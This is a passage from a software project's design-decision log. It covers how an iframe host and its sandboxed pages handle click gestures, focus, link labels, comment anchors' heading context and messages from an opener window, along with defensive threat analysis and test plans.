   Cancel is before the press). And, as for an activation: not a press told in a fight over a
   text field (P120), not one within 250 ms of the person's key on the host's page (P122), not
   one told within a second of their typing with the pointer elsewhere, where the host's page
   sees the pointer (P120), and not one told in or just after a stall of the shell (below). A
   press told while the focus is already in the frame makes the frame the person's from there on,
   as a move they made into it does.
6. **A stalled shell.** The shell notes a press when it hears it. Where the page shares the
   shell's thread, a page that holds it from its own click handler makes that as late as it
   likes, past the person going back to the host's page (P111, after its review). An activation
   seen after a stall is uncertain because the look that sees it turn on is the first look after
   the stall, and says its gap. A press is another message: when the page lets go, the shell's own
   timer may run first and say the stall, and the press follow a moment later with no gap of its
   own (seen on the first cut of this decision: `leak/served/nested-stall.spec.ts` failed on
   Chromium with frames in process). So the host notes when the shell was last seen to have
   stalled (a report or a heartbeat after more than `SHELL_STALL_MS` of silence, or a report that
   says such a gap), and a press told within `SHELL_AFTER_STALL_MS` (500 ms) of that is no one's.
7. **What the page says next follows the press.** A call made in the press's own handler (a tap's
   click, a key's click) leaves the page a moment after the press does, on another channel, and
   could arrive first. After it tells a press, the runtime holds what it posts to its host until
   the shell answers on the port, which the shell does only after it has told the host; 250 ms
   without an answer and it holds nothing back. Content that posts past the runtime orders its
   own messages, at its own cost.
8. **A load that isn't a new document.** WebKit fires the frame's `load` for a navigation within
   the document (P142). The shell then sends a second port to a runtime that takes only one, and
   would hear the first no more. That runtime answers the second port on the first (`1`: this
   document is still here), which only it can, and the shell goes back to the first and shuts the
   new one. A new document's runtime never has the port before.
9. **Nested pages only** (`plan.press`, from `nested: true`). A served, opaque or proxied page's
   runtime carries the code and installs none of it; their plans are as before.

**Why the rejected alternative holds now.** What P111 feared was the content speaking as the
runtime. It can't post on a port it never holds (2), and can't make the runtime post for an event
it made up (4: `isTrusted` is an own, unforgeable property of each event; nothing else it could
shape decides, since the tag, type, key, repeat, pointer type, target and form are read through
getters taken before it ran). The runtime's word here stands where its other walls do (the
navigation guard, P129, P130): its code runs first and calls only what it kept.

**What it does not say.** Which element was pressed, or that the press was meant for the call
that follows. That is the activation rule's own limit. Content can put the focus on its own
button and wait for the person's Enter meant for something else: with the shell's activation off
that already passed for a gesture (P111, P120's residual); now it does within 5 s of the last
gesture too, under the same rules of item 5.

**Threat.** One message more from the shell to the page (a port, nothing in it), two content-free
values on that port, and two numbers more in the shell's state. No secret is in any of them. The
gate P111 keeps shut for 5 s after any gesture now opens for a second after a real press in the
page: the case P111's "Threat it re-opens" (4) accepted as a loss is the one given back. A page
that could take the port could tell presses that never were, and with the person active on the
host's page within 5 s open a comment composer or keep the keyboard: items 2 and 4 are what
stands in the way, each with a control that takes it out.

**Residual.** A key on a control that isn't native (a `div` with `role="button"`, a custom
element) tells nothing: the 5 s of P111 stay for it. So they do on an engine where the runtime
can't install all of this (one without `PointerEvent`, say): nothing is told there. A press within 500 ms
of a stall of the shell is dropped, a slow page's own included. The shell's stamp is when it
heard the press, a message's time after it was made: a press on the host's page within that time
of a press in the page reads as before it.

**Tested.** `test/nested.test.ts` (the shell's script in a stub page): one port per load; a press
is told to the host before it is answered; anything else on the port is none; a new load's port
replaces the last and forgets its press; "still here" restores the port before; the plan asks
only a nested page; `shellPress`, `shellSaw` and `personMoved` on a press told.
`leak/served/nested-press.spec.ts`, real input only, on full Chromium, the headless shell, WebKit
and Firefox: a second and a third press after presses on the host's page open `comments` (refused
before this decision on full Chromium and Firefox); Enter on the page's button, its call made in the key's
own click, is allowed (not Firefox, where a page's own `focus()` puts no key on its button); a
page's `focus()` 700 ms after a second press, the person back in the host's composer, is taken
back; every event a page can dispatch tells nothing; typing in a text field, one with
`role="button"`, one in a custom element with that role, and an editable button tells nothing; a
held key is one press; Enter typed in a field tells none though the page moves the focus to its
button as the key goes down, and none though a form clicks its button for it; a
finger that scrolls tells none and a tap one (Chromium, the only engine a test can drag a finger
on); content's first listener hears no port; a port message content sends itself first is not
taken and takes no place (Firefox makes no such event); a page can't open its document again,
at a later moment or as soon as it runs; a press after a link within the document is heard; the
host's rule on a press told after a stall.
Negative controls, each failing its probe on every engine it names: `press-untrusted`,
`press-role`, `press-editable`, `press-repeat`, `press-key-click`, `press-submit` (behind
`press-key-click`: it fails its probe with both out), `press-touch-down` (Chromium),
`press-port-heard`, `press-port-forged` (Chromium, WebKit), `press-open-lock`,
`press-still-here` (WebKit), `press-host-input`, and `shell-stall` (now this rule's too). No
control for item 7 (an order between two channels: with the hold out it is lost only sometimes),
nor for "only the last load's port" (nothing of a document outlives it to speak on the port it
held: a second wall behind item 2, held by the unit test).

**Revisit when** an engine shows the host's page a press in an out-of-process frame (P111's own
condition: this and the activation rule could then both go); a host reports the residual for
controls that aren't native (then a rule for `role` that typing can't satisfy); or the 500 ms
after a stall drops presses people notice.

## P149 · 2026-11-11 · What guessed at the person's intent is taken out: nested pages, the focus guard, the proof of a click but `copyText`'s · Accepted

**Context.** A host reported that a page's own "comment" button, pressed by a real person,
was refused: "This needs a click". The press was real. `comments.open` asked for a gesture
*with the host page's focus in the calling frame* (P109), the host's page can't see a press
inside a cross-site frame (out of process on full Chromium; no event on Firefox), and so the
rule ran on a guess: `:active`, the pointer's place, the time since the last key, and for a
nested page its shell's word on its activation (P111), then on which keys count (P120, P122),
then on each real press told over a port (P148), with a storage design for nested pages next in
line. Each step made the guess better and the machine larger, and each release still refused
some real clicks. The question that should have come first: what does the check protect?

**What the checks protected.** Followed to the end, each one of them stops a page from *asking
at a moment it picks*, never from doing:

- `sendPrompt`, `openLink`, `downloadFile`, `artifact.publish`, `assets.delete`: each already
  ends at the person's confirmation, shown the whole effect, and declines mute the display. A
  page that asks unprompted gets a dialog the person says no to.
- `comments.open`: opens the host's composer with a draft that posts nothing by itself; the
  host's handler may answer no (P108's duties stand).
- A marker's `activated`: opens the host's view of a mark, which takes no focus and no press
  for its first 500 ms (§6's guard stands).
- The focus guard: gave the keyboard back when a page took it. P123 had already accepted that
  it couldn't hold (typing slower than one key per 250 ms passed it), so it was a wall with a
  known hole whose false positives were the person's own clicks.

And the proof itself proved little: the host-side check passed for any click anywhere on the
host's page in the last 5 s, and the shell-side one is the content's own realm speaking.

**Decision.**

1. **No proof of a click is asked by default, but `copyText`'s.** The default gates of
   `sendPrompt`, `openLink` and `downloadFile` are `confirm` and a rate of 30 a minute (they had
   no rate: the gesture was their bound, so they get one); `comments` keeps its rate alone;
   `artifact.publish` and `assets.delete` keep `confirm`. `copyText` keeps `user-activation`:
   it has no confirmation, the clipboard is the person's, and the browser's own rule for writing
   it is a gesture. The gate itself stays in the vocabulary: a host may name `user-activation`
   for any capability or method (`gates`, `methodGates`), and the shell and the bridge check it
   as before. `CapabilitySpec.inFrame` (P109's "in the calling frame") is removed.
2. **A marker's `activated` is taken with or without a gesture** (supersedes P105's point 2).
   Every other check on it stands: only for a mark the host shows with a marker, rebuilt,
   clamped, within the rate.
3. **The focus guard is removed** (supersedes P109's decisions 1 and 2; P123's risk stays
   accepted, now without a guard in front of it). No `focusTaken`, no `onFocusTaken`, no display
   stopped for taking the keyboard, no shell words about focus. `display.focus()` is the
   frame's own `focus()`. `focusField(field)` stays as a plain helper (it blurs a frame that
   holds the focus, then focuses the field: Firefox ignores a plain `focus()` there).
   `Surface.focused`, where a platform gives it, says only whether the keyboard is in the
   display (the frame's root's `activeElement`), and only the find shortcut reads it (P131).
4. **Nested pages are removed** (supersedes P111, P114, P120, P121's M1 and M2, P122, P136,
   P148). `nested: true` is no field; the shell document, its label (`porthole-<…>`), its
   namespace (`porthole/shell/*`), its press port and the `/server` routes and helpers for it
   are gone. They existed to give the guard and `comments.open` a realm the page couldn't speak
   for; with nothing left to ask it, the mode is a second way to serve a page with no reader.
   The label prefix `porthole-` stays reserved (`PORTHOLE_LABEL_PREFIX`): no host's naming makes
   one.
5. **What stays, and is not this kind of rule.** P135 and P137 (a late `focusMark` doesn't land
   once the person has moved on) guard the host's *own* move of the focus, not the page's. The
   find shortcut's focus rule (P131) refuses no real press: the key is always pressed in the
   frame. The host view's 500 ms (§6) is the host's own guard of its own controls.

**The served path.** No wall moves: origins, sandboxes, CSP, tickets, the door and every message
check are as in 0.15.3. The page runtime every served document inlines is 0.15.2's with the
nine lines of the nested-only renewal hook taken out (its pin in `test/framed-by.test.ts`);
`use` and `legacy` are unchanged, and follow the plan's gates as they did.

**Rejected.** *Keep the checks and widen the guess again* (a storage relay for nested pages was
designed next): the fifth step on the same road, for a check that protects a moment, not an
effect. *Keep nested mode without the guard*, as an opaque page for scopes that distrust their
own displays: no host uses it, and different scopes already give displays that distrust each
other different origins (THREAT_MODEL S7); it can come back as its own decision with its own
reader. *Remove `copyText`'s click too*: it is the one call with no person between the page and
the effect. *Remove the `user-activation` gate from the vocabulary*: a host with a reason of its
own may still want it, and `copyText` needs it.

**Cost.** A page can interrupt: a confirmation, a composer or a comment view at a moment the
person didn't pick, within 30 a minute, until declines mute it. A page that takes the keyboard
keeps it until the person clicks back. A host that wants the old default for one capability names
the gate again (`gates: ["user-activation", "confirm"]`), with the false refusals that come with
it. A host that served nested pages must go back to served ones (CHANGELOG 0.16.0 says how).

**Tested.** `test/bridge.test.ts` (a gesture gate refuses where named and for `copyText`;
nothing else asks one); `test/agreement.test.ts` (every capability a page can call without a
gesture has a default rate, P103's rule, now three more); `test/runtime-review.test.ts`
(publish and delete: a confirmation with or without a gesture; a host's `methodGates` bring the
gesture back, in the plan and the manual); `test/annotate.test.ts` (a marker's click taken
whatever the platform says of activation, still only for a shown marker); `test/config.test.ts`
(`nested` is refused as an unknown field); `test/sandbox.test.ts` (the static rule on
`allow-same-origin`, re-homed from the nested suite); `test/framed-by.test.ts` (the runtime's
pins). Conformance: `12.prompt-confirm` (a prompt on load is asked, and a no sends nothing),
`12.raw-message` (a raw `ui/message` is asked too), `12.copy-text` and the new `12.raw-copy`
(the gesture gate that stays, shell side and host side; controls `shell-gesture`,
`host-gesture`). 28 negative controls go with the code they took out (the registry and
DESIGN.md's table); `leak/late-word.spec.ts` keeps `chromium-oopif`'s one case.

**Revisit when** an engine tells a host's page, truthfully, that the person pressed inside a
cross-site frame (then a check could be a fact, not a guess); a host reports the interruptions
as abuse its own handler can't bound; or a host needs an opaque page inside a shared scope
(nested pages' one use that was not the guard).

**Amended 2026-11-11, before the release.** `chromium-oopif` runs every served case too
(`leak/served/*.spec.ts`, 142 more on full Chromium), not `leak/late-word.spec.ts` alone: with
the nested cases gone the project had seven tests left, and a served display out of process is
the setting the removed guesses failed in. No served case needed a change to pass there.

## P150 · 2026-11-17 · An element pick says where it was picked (`pointDocument`) · Accepted

Amends P133 (what `selected` carries). From Raft (#proj-workspace:#315): a person picks an element
that fills most of the frame (a long section, a whole card list) to comment on a part of it, and the
host's comment card opens at the element's box, far from where they pointed.

**Context.** For an element pick the host knows the element's box (`rect`, clamped to the frame,
P104) and its whole box in the document (`lastLineDocumentRect`, P133). Where that box is most of the
frame, every place derived from it (its corner, its end, its middle) can be a screen away from what
the person clicked. The shell knows the point: the element is found under it.

**Decision.**
1. **`pointDocument`** on `selected`, for an element picked by a pointer only: `{ x, y }`, the point
   the element was picked at in the frame's viewport (a click's or a tap's, the point the element is
   found under; a held finger's press, P112), plus the `scroll` the report already carries, in the
   coordinates of `documentRect` (P132). Read from the event's `clientX`/`clientY` and `placeOf`'s
   one scroll, so it and the last line agree. A pick from the keyboard (a click with no `detail`)
   has none, nor does a text selection.
2. **The host checks it** as it checks a `scroll`: two finite numbers within
   `ANNOTATION_LIMITS.coordinate`. A malformed one drops the whole report (a refusal, as a malformed
   box). One without `scroll` drops the report, as a last line without it does (P137): its place in
   the frame's viewport is it less the scroll. One on a text selection drops the report too: a shell
   never sends it there, and a report is dropped, never repaired (P053).
3. **Unclamped**, as `documentRect` and `lastLineDocumentRect` are: the host clips what it draws from
   it to the frame's box (THREAT_MODEL §6). `rect` stays clamped.

**Compatibility.** Optional and only added. An older shell sends none, and a host places by `rect`
or the last line as before; an older host drops it (each report is rebuilt from known fields).

**Threat.** None opened, and no isolation change: no wall, gate, rate or method moves. It is the
page's word, as every box is: a page can say any point, which places the host's own UI somewhere in
the page's own document, and the host clips that to the frame, so it reaches no further than
`documentRect` already does (P132). It grants nothing and is never a fact about the person's press:
a page can send it for a pick that wasn't, within the checks a `selected` already has (taken only
while the host asked for elements). The page learns nothing new (it goes from the frame to the host).

**Tested.** `test/annotate.test.ts` "the point picked (P150)": kept on an element pick, rebuilt from
known fields, unclamped; malformed ones (`NaN`, `Infinity`, a string, no `y`, past the limit, an
array) drop the report; none without `scroll`, none on a text selection; through `createHost`,
`rect` clamped and the point as the shell said. `leak/annotate.spec.ts` "an element pick says where
it was clicked…" (three engines; written here and not run, test runs being paused where it was
written: CI runs it): a click on a block taller than the frame, the page scrolled, reports the
click's point plus the scroll; a pick from the keyboard reports none.

**Rejected.**
- The press (`pointerdown`) rather than the click's point: a press dragged past an element picks the
  one under the release, and a card at the press would sit beside the wrong element.
- The point in the frame's viewport, clamped, like `rect`: it would move with every scroll, and a
  host following the pick (P138) places from document coordinates already.
- A point on text selections: the selection's last line places a composer already (P133).

**Revisit when** a host wants the point followed as the element moves (P138's `selectionTracked`
carries boxes only), or a pick from the keyboard should say a point (the focused element's own).

## P151 · 2026-11-19 · Link labels: the host's titles for bare links (`linkLabels`) · Accepted

From Raft: an Artifact page links to other Artifacts, and a link written as its own address shows
the raw URL. The host knows each linked Artifact's title as this viewer may see it; the page doesn't
(and mustn't be trusted to say which links it has).

**Context.** The host can't read or change a display's DOM across origins; the shell can, in the
content's realm. Find in page (P131) set the pattern for a host feature drawn by the shell: Porthole's
own messages, built-ins taken before content runs (P129), the host's word scoped to the content it
was given for.

**Decision.**
1. **A declared capability, `linkLabels`**, served as an event, in no preset by default. A config
   that doesn't declare it gets no runtime (spliced in find's place, after it, so the shell
   runtime's own bytes, pinned by P145, don't change), and a host that doesn't declare it sends
   nothing; a shell without it ignores the message (an unknown notification).
2. **Host → frame only.** `porthole/links.label { labels: [{ href, text, tag? }] }`, a notification;
   the frame answers nothing and reports nothing. The host labels from its own list of what the page
   links to; the page never reports its links.
3. **Bounded and checked on both sides.** At most 500 labels; `href` an absolute http(s) URL of at
   most 2,048 characters, as the platform's parser writes it; `text` at most 300, its bidirectional
   controls (U+202A–U+202E, U+2066–U+2069, U+200E, U+200F) taken out, not blank; `tag`
   `[a-z0-9-]{1,32}`, else left out. A malformed label is dropped, the rest applied (P053's rule for
   reports, for the host's own words here); anything but a list is the host's `TypeError`. The shell
   holds the message to the same bounds by comparisons only.
4. **Which links.** Each HTML `a` and `area` whose `href`, resolved against the document's base by
   the platform's own URL parser, equals a label's `href` exactly. No other normalising: the WHATWG
   parse already settles case and an empty path's slash, and the shell has no rule for a path's
   trailing slash, so none is invented here.
5. **Bare only, text only.** A bare link (its only child a text node whose words, trimmed of ASCII
   white space, are its `href` as written, also trimmed, or as resolved) has that node's words
   replaced by the label's, through the kept `nodeValue` setter: never markup, no node inserted. A
   link with words or markup of its own keeps them. Every link to the address, bare or not, gets
   `data-porthole-label="<tag>"`. The words a link had are kept and given back when a later set (or
   an empty one) no longer labels it, if its node still holds the label's words; words the page
   wrote since are its own.
6. **Again as the document changes**, once its changes settle (150 ms quiet, at most a second late,
   as find), its own changes' records taken so they set off nothing.
7. **Scoped like a find query.** The labels hold for the content they were given for: a new run or
   other content forgets them (other content also gets an empty set); the host labels each document
   again. Another page of the content's own set (P084) is the same content: each later document of
   a run that says it is ready is given them again, through the bridge's gates, `linkLabels`'s rate
   (60 a minute by default) bounding how often. The React prop `linkLabels` is sent when it changes
   and again to each new document.

**Compatibility.** Only added. A host that doesn't declare `linkLabels` is unchanged, and so is every
document whose config doesn't declare it, byte for byte. A newer host with an older shell sends a
notification nobody hears: nothing is labelled.

**Threat.** No wall, gate or method of an existing capability moves. What it opens: the labels'
text goes into the content's realm (object titles as this viewer may see them, which the page's
author may not know), and a page with a way out can send them on, as with find's queries (P131).
Bounded by the host: declared per config, and the host sends only titles the viewer may see and the
page may learn (THREAT_MODEL §6). The page can read, rewrite, hide or fake a label, or draw a
lookalike: a label is never a trust signal and the host never acts on one. Text only and no bidi
controls, so a title neither adds elements nor reorders what is drawn after it. The cost a page can
put on the shell: one pass over its links per settled change, at most 500 labels; on the host: a
re-send per later document, rate-limited.

**Tested.** `test/links.test.ts` (the bare rule, the shell's reading of a label set, the host's
checks and limits, the splice after find's and its built-ins, `createHost` sending, de-duplicating,
forgetting on a reload and on other content, a later page given them again within the rate, the
bridge's event). `leak/link-labels.spec.ts` on three engines: a bare link labelled, a worded link
untouched but tagged, another address untouched, malformed and oversized labels dropped, bidi
controls out, a link added later labelled, a page's own message labelling nothing, a new set and an
empty one restoring, markup kept as text, a new run forgetting. Negative controls: `link-label-text`
(a label written as the link's `innerHTML`: the markup probe fails, and so does the restore probe,
the label's node being gone) and `link-label-forget` (labels kept across runs: the new-run probe
fails). Run where it was written: the browser spec on Chromium (all pass) and, under each negative
control, exactly its registered tests failing; the unit tests and the other two engines: CI's full
set.

**Known limits.**
- *A label changes the words a comment anchors to.* Anchors that quote the page's text (annotate)
  are found again by that text. Words selected while a link showed its label won't be found by a
  viewer who isn't given that label (it may see "no access" or the address), nor after the title
  changes; such an anchor is handled as any anchor whose text is gone (the host's lost-anchor case).
  Words around the link, and a selection of the address while it showed the address, are unaffected.
- *Labels are the host's for one content.* The React prop is sent to each new document right away,
  so a host that changes `content` before its labels must pass `[]` until the new ones are in hand
  (ADOPTING § Link labels), or the last content's titles reach the new page.

**Rejected.**
- The page reports its links and the host answers titles: the page would choose what the host looks
  up, and learn which addresses the host knows, from its answers.
- Labelling every link to the address, worded or not: a page's own words are its author's choice,
  and replacing them changes what the page says.
- `innerHTML` or a styled element for a title (an icon, a chip): markup in the content's tree from
  the host's text; the tag gives a style hook instead.
- Keeping labels across runs or content: another page would learn the last one's titles.
- Normalising further (a trailing slash, a query's order, `http` and `https` alike): each rule is a
  way for one label to cover an address the host didn't name.

**Revisit when** a host wants links inside open shadow roots or a page's own frames labelled, labels
for relative addresses on the content's own origin, or a title shown beside a worded link (a
tooltip) rather than only in place of a bare one.

## P152 · 2026-11-19 · An anchor says where it is in the page (`context`: its headings and region) · Accepted; amended by P153

Amends P053 (what an anchor carries). A comment's readers, people and agents, often can't tell
which part of the page it is on: the anchor's CSS selector starts at the nearest id, so it names a
section only where the page gave its sections ids, and its label and quote say what was picked, not
where.

**Context.** A page already says how it is laid out to whoever can't see it: its headings and their
levels, the names of its tab panels, labelled sections and figures. That is the outline a reader
would give ("under Results, in the Revenue tab"). The shell can read it at the pick, as it reads
the label, with the DOM's own functions taken before content runs.

**Decision.**
1. **`anchor.context`**, optional, on element and text anchors: `{ headings?, region? }`, built in
   the shell (`ANCHOR_CONTEXT`, `src/shell/annotate.ts`) from the element picked, or the element a
   selection starts in.
   - `headings`: the outline down to it, outermost first. The candidates are h1 to h6 and
     `[role~=heading]` (a tag whose role says otherwise is none); a level is `aria-level` (1 or
     more, past 6 read as 6), else the tag's number, else 2. Walking back from it in document
     order, a heading is kept when its level is lower than the lowest kept so far; one it is, or
     is inside, is the last. A heading that isn't rendered (no client rects, inside `[hidden]`,
     `[aria-hidden=true]` or `[inert]`, or `visibility: hidden`) is skipped, so a hidden tab
     panel's heading is never named; a rendered one with no words still ends the walk at its
     level, unnamed. Each is its `aria-label`, else its text.
   - `region`: the name of the nearest container around it that has one: `role=tabpanel`, `region`,
     `dialog` or `alertdialog`, and a `section`, `article`, `aside`, `nav`, `form` or `dialog`
     with no other role, by `aria-labelledby` (each id's words) or `aria-label`; a `figure` by
     those or its `figcaption`.
   - Each text squashed, bidi controls and zero-width characters out, at most 80 characters (a
     longer one cut, with an ellipsis); at most 6 headings. Absent where both are empty, and where
     reading the page throws (the pick goes on without it).
   - Bounded at each pick: the document's headings found by halving its list, at most 1,000 looked
     back at, 64 containers up, 1,000 characters of any one text read.
2. **The host checks it** in `parseAnchor`, so on every report and every stored anchor:
   `ANNOTATION_LIMITS.headings` (6) headings of `heading` (80) characters each, a `region` of
   `region` (80). A `context` that isn't an object, headings that aren't an array of strings, or
   anything past a limit drops the anchor (and its report: a report is dropped, never repaired,
   P053). What is kept is shown text, cleaned as a label is (P105's `withoutUnseen`), its spaces
   squashed; a heading cleaned to nothing is left out, and a `context` left empty is omitted.
3. **Not sent back.** `checkMarks` leaves `context` off the anchors `show` sends into the frame: the
   shell finds a mark by its selectors, and needs none of it.

**Compatibility.** Optional and only added. An anchor without `context` (every stored one, an older
shell's) is valid as before; an older host drops the field (anchors are rebuilt from known fields).
The annotation runtime every served page carries changes (its pinned hash, P145).

**Threat.** None opened, and no isolation change: no wall, gate, rate or method moves. It is the
page's text, of the kind the host already takes as a label (which can be a never-shown
`aria-label`, P105) or a quote, so it tells the host nothing new about the page, and the page learns
nothing (it goes from the frame to the host, and not back). A page can put any words there, as it
can in its headings: a reader or a model takes it as what the page says, never as a fact or an
instruction (THREAT_MODEL §7). Its size is bounded by the host's limits, whatever the shell sends.

**Tested.** `test/annotate.test.ts` "where an anchor is in the page (P152)": `ANCHOR_CONTEXT` over a
stand-in DOM: the chain h1 > h2 > h3 with an earlier section passed over, a heading picked (and an
element inside one) last, a section picked named by the headings before it; `role=heading` with and
without `aria-level`, a role that unmakes a heading; a hidden tab's heading skipped and the shown
tab panel named by its tab; regions by `aria-labelledby`, `aria-label` and `figcaption`, an
unnamed section passed to the named one around it; no headings and no region (and only a hidden
heading) give none, nor does a page whose DOM throws; 80-character caps with an ellipsis, 6
headings, bidi controls out, the shell's caps the host's; spliced with its built-ins taken before
content runs, on both kinds of anchor. The host's check: kept and rebuilt, cleaned and squashed,
emptied parts left out, malformed or oversized ones drop the anchor and the report, left off what
`checkMarks` sends; through `createHost`, a cleaned one reported and a malformed one's report
dropped. `test/framed-by.test.ts`: the annotation runtime's new pin. `leak/annotate.spec.ts` "an
anchor says where it is in the page…" (three engines; written here and not run, test runs being
paused where it was written: CI runs it): a pick in the shown tab panel names the headings above
it but neither hidden tab's (`hidden`, `display: none`) and the panel's tab; a heading picked is
last; a text selection carries the same; a page with neither carries no `context`.

**Rejected.**
- *A path of ids or classes instead*: the page's names for itself (`div.col-2`) say nothing to a
  reader; the outline is what the page says to people.
- *The nearest heading only*: "Revenue" under "Costs" and under "Results" reads alike; the chain
  says which.
- *Every preceding heading, hidden or not*: a hidden tab's heading names a part the person never
  saw, and points the reader at the wrong one.
- *Repairing an oversized `context` on the host (cutting it)*: the shell never sends one; a page
  that does is lying, and its report is dropped as any malformed report is.
- *Sending `context` back into the frame with marks*: the shell doesn't need it, and the less of
  the host's stored anchor the frame reads, the better.

**Revisit when** readers want more of the outline (a list item's number, a table's row and column
headers), or a host wants the context recomputed when a mark is found again after the page changed.

## P153 · 2026-11-19 · An anchor's headings: an element's own heading, and not the page's only h1 · Accepted

Amends P152 (how `context.headings` is chosen). From P152 tried on real comments, two ways the
outline read wrong; both fixes agreed with the owner of the text agents read (Sage).

**Context.**
- *An element holding its own heading was put under the section before it.* P152 counts only the
  headings before the target or around it. A card's `<header>` picked (`#f-row-2 > header`, holding
  `<h3>频道，@ 了你</h3>`) came out under the card before's h3: the nearest heading before the header
  is the previous card's, and the header's own is after its start. The same for a section picked
  with its h3 inside it.
- *Every comment repeated the page's title.* Most pages have one h1, the title, and the reader
  knows which page a comment is on: "Quarterly report › Results › Revenue" says nothing in its first
  part that the page doesn't, and takes a sixth of the chain.

**Decision.**
1. **An element's own heading.** Where the target holds rendered headings, the one of the lowest
   level among them, if there is exactly one, is the target's own: the chain is the one it would
   have if that heading were picked (so it is last, and those above it inside the target, of a
   higher level, are passed over). Where several share the lowest level (a list of cards, each with
   its h3), none is the target's: the chain is P152's, the headings before and around it. The
   headings inside the target are the run of the document's list right after the halving's
   position (each inside it by `compareDocumentPosition`'s "contained by", a new read through the
   function taken before content runs); at most 1,000 are looked at, and a target holding more has
   none of its own.
2. **Not the page's only h1.** Where the chain has more than one heading and starts with a level-1
   heading (by the level P152 reads, so `role=heading` with `aria-level=1` is one, and an h1 with
   `aria-level=2` isn't), and the document has exactly one rendered level-1 heading, that one is
   left out. A chain that is the h1 alone keeps it (or the comment says no section at all); a page
   with two or more level-1 headings keeps them, as it has parts with titles of their own. The count
   stops at the second one found and looks at most at 1,000 of the document's headings; a page with
   more is not known to have only one, and keeps its h1. A heading that isn't rendered counts for
   neither rule, as for P152.

**Compatibility.** No field, limit or check changes: an anchor's `context` is shorter (no repeated
title) or names the right section, within P152's shape. Stored anchors keep the context they were
taken with. The annotation runtime every served page carries changes (its pinned hash, P145).

**Threat.** None opened, and no isolation change: no wall, gate, rate or method moves. The same
page text P152 reads, from the same rendered headings, through the DOM's own functions taken before
content runs (`compareDocumentPosition`, already taken for P152's order). Bounded as P152 is: the
extra reads are at most 1,000 headings inside the target and 1,000 counted for the h1s, each a level
read and, for the ones that could matter, a rendered check.

**Tested.** `test/annotate.test.ts` "where an anchor is in the page (P152)", over the stand-in DOM:
a card's header picked gets its own h3, not the card before's; a section with a h5, an h3 and h4s
picked gets its h3; a container of three cards, each an h3 with an h4, gets the chain from before
it, and one card of them its own; with two of the three hidden, the one shown is the container's
own, and a container whose only heading is hidden has none; the page's only h1 left out above
deeper headings, kept alone and when picked; two h1s kept; `role=heading` with `aria-level=1` an
h1, alone (left out) and beside a native one (both kept); an h1 with `aria-level=2` not one; a
hidden h1 not counted; the bounds (1,000 inside a target, 1,000 counted for the h1s, each just
within and just past); the runtime's `inside` read through the `compareDocumentPosition` taken
before content runs. P152's tests now expect the only h1 left out, or have a second h1 where they
test something else. `test/framed-by.test.ts`: the annotation runtime's new pin.
`leak/annotate.spec.ts` "an anchor says where it is in the page…" (three engines; written here and
not run here: CI runs it): the page's only h1 left out, and a card's header picked (in its padding,
so the header and not its h3) gets its own h3.

**Rejected.**
- *The first heading inside the target*: a kicker or a card's small label (an h5 before the h3)
  would name it.
- *One of several top-level headings inside (the first)*: a list of cards picked is the list, not
  its first card; the section around it says where it is.
- *Leaving out every h1, or the first heading whatever its level*: a page in parts with an h1 each
  says which part by it, and a page whose top heading is an h2 has no title to leave out.
- *Leaving out the h1 when it is the only heading*: the comment would say no section, though the
  page has one.
- *The page's `<title>` compared with the h1*: they often differ in a word, and the reader knows
  the page either way.

**Revisit when** a host shows the page's title beside comments elsewhere and wants the chain to
carry it, or a page's own heading should come from a container's `aria-labelledby` (a card
labelled by its h3) rather than its headings.

## P154 · 2026-11-20 · A frame's host is its parent, or that parent's opener · Accepted

**Context.** Raft Desktop draws an Artifact into an object window: its main page opens
`window.open("about:blank", "raft-object-window-1")`, writes the child's document, and renders the
viewer into it through a React portal, so all the host's code, Porthole's included, runs in the
main page's realm. The display's frame loaded and its shell asked `ui/initialize` again and again;
after the load timeout the viewer said it didn't load. The same Artifact in the main window ran.
Reproduced in Chromium (opaque mode, a portal into an `about:blank` child written as Raft writes
it): the host heard every request in the child (from its frame's window, at its origin) and
answered each; every answer reached the shell with `event.source` the child's opener, not
`window.parent`, and the shell dropped it. A message's source is the window of the code that
called `postMessage` (the incumbent realm), not the window the target frame is in. Calling the
child's own `postMessage` through `Reflect.apply`, its `setTimeout`, `queueMicrotask` or a
`Promise` of its realm changes nothing; only a function compiled in the child does (`Function`,
an inline script), which a host's CSP rightly forbids (Raft's: `script-src 'self'` and hashes).

**Decision.** A frame's host is its parent window, or that parent's opener. The shell reads both
once, at its start, before content runs (`hostWindow`, `hostOpener`), and each of its message
listeners (the shell's own, annotations', find's, link labels') takes a message only when its
source is one of them (`fromHostWindow`) and its origin is one of the plan's, as before. The MCP
Apps sandbox proxy does the same for the view's HTML. The host's side is unchanged: it hears its
frame's window and origin alone, on the frame's own document's window.

**What it doesn't widen.**
- The plan's origins are unchanged: an opener at any other origin is never heard. In served mode
  they are the server's `hostOrigins`; opaque, the host page's own. Tested:
  `leak/host-opener.spec.ts` `[opener.unheard]`, a page outside them that opened the host's page
  reaches the frame and says a `ui/initialize` answer (the id the shell asked with) and a find
  query: neither is taken; `[opener.loads]` is its positive control (the same words from the
  frame's parent are), and the `opener-origins` control (the shell's and find's listeners without
  their origins check) fails it. Every origin in the plan can thus drive a display in a host window
  it opened, and must be trusted as the host itself (THREAT_MODEL).
- Read once, before content runs: content can replace its own `window.parent` (it is
  `[Replaceable]`), never what was read. The parent's `opener` is read on a cross-origin window,
  where content can define or replace nothing.
- A null opener (a host page in its own tab, an iframe's parent, a window opened `noopener` or
  whose opener was cleared) matches nothing, and a message with no source is no one's: nothing is
  heard that wasn't before.
- A shell on a tab of its own (P139: its parent is itself) reads no opener.

**Compatibility.** A display in the host's own page behaves as before. One in a window the host
opened works once the host and the content server are both upgraded; the window must be
same-origin with the host page, with a document written into it (an untouched `about:blank` says
`location.origin` `"null"`, refused by an opaque display). The shell runtime every served document
carries changes, and annotations' and find's (their pinned hashes, P145); `use` and `legacy` are
unchanged.

**Tested.** `leak/react.spec.ts` "a display drawn into a window the host opened, from the host's
own page, handshakes and runs": the test app opens an `about:blank` child on a click, writes its
document and draws an artifact into it through a portal; the content shows and the display
initializes and loads (Chromium, Firefox and WebKit; each fails without this change: the content
never shows). Opened from a script Playwright evaluates, Firefox leaves the written child at
`about:blank` (origin `"null"`); from a click it takes its opener's address, as in a host.
`test/framed-by.test.ts`: the runtime's new pins. `test/shell.test.ts`, `test/find.test.ts`,
`test/links.test.ts`: the listeners' checks as written; `leak/weakenings.ts`' `embed-origins`
control follows the new text.

**Rejected.**
- *Sending from the host's window* (a relay compiled in the child: `new child.Function`, an
  injected script): a host's CSP forbids it, and a relay the host must serve is one more thing to
  get wrong.
- *A `MessageChannel` from the handshake on*: a protocol change for every shell and host for one
